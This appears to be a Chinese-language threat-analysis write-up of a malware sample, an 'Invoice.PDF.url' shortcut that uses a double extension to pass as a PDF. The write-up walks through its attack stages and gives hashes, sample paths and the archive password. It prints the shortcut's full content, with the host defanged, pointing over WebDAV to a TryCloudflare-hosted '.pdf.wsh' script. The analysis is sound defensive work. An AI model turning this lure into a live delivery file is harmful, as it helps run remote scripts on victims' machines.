# [sample] WinURL_TryCloudflare_2026Jun_InvoicePdfWshWebDAV_8b35a9b2（2026-06-15 财务发票 `Invoice.PDF.url`：TryCloudflare `@SSL` UNC 指向 `.pdf.wsh` 远程脚本实样）

* **攻击类型**：其他用户行为诱骗 · 快捷方式双扩展名诱饵与云隧道 WebDAV 远程脚本投递
* **活跃时间与地区**：2026-06-15 首次捕获（MalwareBazaar 入库） · 面向 Windows 财务及办公终端；原档案未披露具体受害地区、感染规模与涉案金额
* **涉事软件与样本**：
  * **诱饵文件名与载体**：`Invoice.PDF.url`（MalwareBazaar 元数据记录交付名；Windows `InternetShortcut` 纯文本，体积 `200` 字节）
  * **恶意家族标签**：`TryCloudflare-WSH-URL`
  * **远程隧道与目标路径（已去活）**：`\\bath-physics-satisfaction-congress[.]trycloudflare[.]com@SSL\DavWWWRoot\\u54830564\\Scan_04803785693[.]pdf[.]wsh\`（远端 `.wsh` 文件未包含于当前单包归档内）
  * **SHA-256**：`8b35a9b27ff43732ea29eb17924747a3ca478bdaf51f2c2b532182ddead3e063`（加密归档 SHA-256：`1a2b9ea767b4d8a28485f7e7f32b34009927f234cf99d4bbee2ad441d6b2dedb`，体积 `445` 字节）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/TryCloudflare-WSH-URL_8b35a9b27ff4_8b35a9b27ff43732ea29eb17924747a3ca478bdaf51f2c2b532182ddead3e063.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/TryCloudflare-WSH-URL_8b35a9b27ff43732.url`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：财务发票双扩展名快捷方式投递

* **行为序列与强迫交互**：
  1. 攻击者以财务发票主题投递 200 字节 `.url` 文件（元数据记录交付名为 `Invoice.PDF.url`），借助 Windows 默认隐藏 `.url` 扩展名的界面特性营造 `.PDF` 文件假象。
  2. 文件本身不内嵌任何本地可执行代码或弹窗表单，借纯文本快捷方式降低网关与静态文件检查阻力。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（本地 `.url` 实体仅包含快捷方式配置字段，无界面文本或密码输入框）。

#### 阶段 2：原生 UNC `@SSL\DavWWWRoot` 云隧道共享挂载

* **行为序列与强迫交互**：
  1. 受害者双击打开后，系统解析 `URL` 字段中的原生双反斜杠 UNC 路径（未使用 `file://` 前缀），通过 WebDAV-over-HTTPS（`@SSL\DavWWWRoot`）挂载临时 `trycloudflare[.]com` 隧道暴露的远端目录。
  2. 非 `http(s)` 形式的原生 UNC 写法可造成部分仅抽取标准 Web URL 的静态解析管线遗漏该远程目标。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：指向 `.pdf.wsh` 控制文件与静态边界

* **行为序列与强迫交互**：
  1. 远程目录目标文件 `Scan_04803785693[.]pdf[.]wsh` 采用 `.pdf.wsh` 双扩展名伪装，利用 Windows Script Host（`.wsh`）作为脚本触发载体。
  2. 静态边界：本地归档仅存该 200 字节 `.url` 快捷方式文本，远端 `.wsh` 本体及其执行内容与下游载荷类型（窃密或远控）未落盘，属于基于快捷方式路径字符串的推理范围。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **原生 UNC 路径与标准 CLSID 快捷方式配置（已去活）**：
  * 全文为 200 字节明文 `[InternetShortcut]` 文本，采用标准快捷方式 CLSID `{000214A0-0000-0000-C000-000000000046}` 与 `Prop3=19,9`；`URL` 字段直接使用 `\\...trycloudflare[.]com@SSL\DavWWWRoot\\u54830564\\...` UNC 形式，尾部指向 `.pdf.wsh` 文件名：
```ini
[InternetShortcut]
URL=\\bath-physics-satisfaction-congress[.]trycloudflare[.]com@SSL\DavWWWRoot\\u54830564\\Scan_04803785693[.]pdf[.]wsh\
IDList=
HotKey=0
[{000214A0-0000-0000-C000-000000000046}]
Prop3=19,9
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇基于原档案记录与本地落盘实样静态核验整理）
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/8b35a9b27ff43732ea29eb17924747a3ca478bdaf51f2c2b532182ddead3e063/](https://bazaar.abuse.ch/sample/8b35a9b27ff43732ea29eb17924747a3ca478bdaf51f2c2b532182ddead3e063/)
  * **完整 SHA-256**：`8b35a9b27ff43732ea29eb17924747a3ca478bdaf51f2c2b532182ddead3e063`（加密归档 SHA-256：`1a2b9ea767b4d8a28485f7e7f32b34009927f234cf99d4bbee2ad441d6b2dedb`）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/TryCloudflare-WSH-URL_8b35a9b27ff4_8b35a9b27ff43732ea29eb17924747a3ca478bdaf51f2c2b532182ddead3e063.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/TryCloudflare-WSH-URL_8b35a9b27ff43732.url`
  * **关联本地历史归档路径**：`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\8b35a9b27ff43732\8b35a9b27ff43732ea29eb17924747a3ca478bdaf51f2c2b532182ddead3e063.url`；`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\8b35a9b27ff43732ea29eb17924747a3ca478bdaf51f2c2b532182ddead3e063.zip`（归档密码 `infected`）
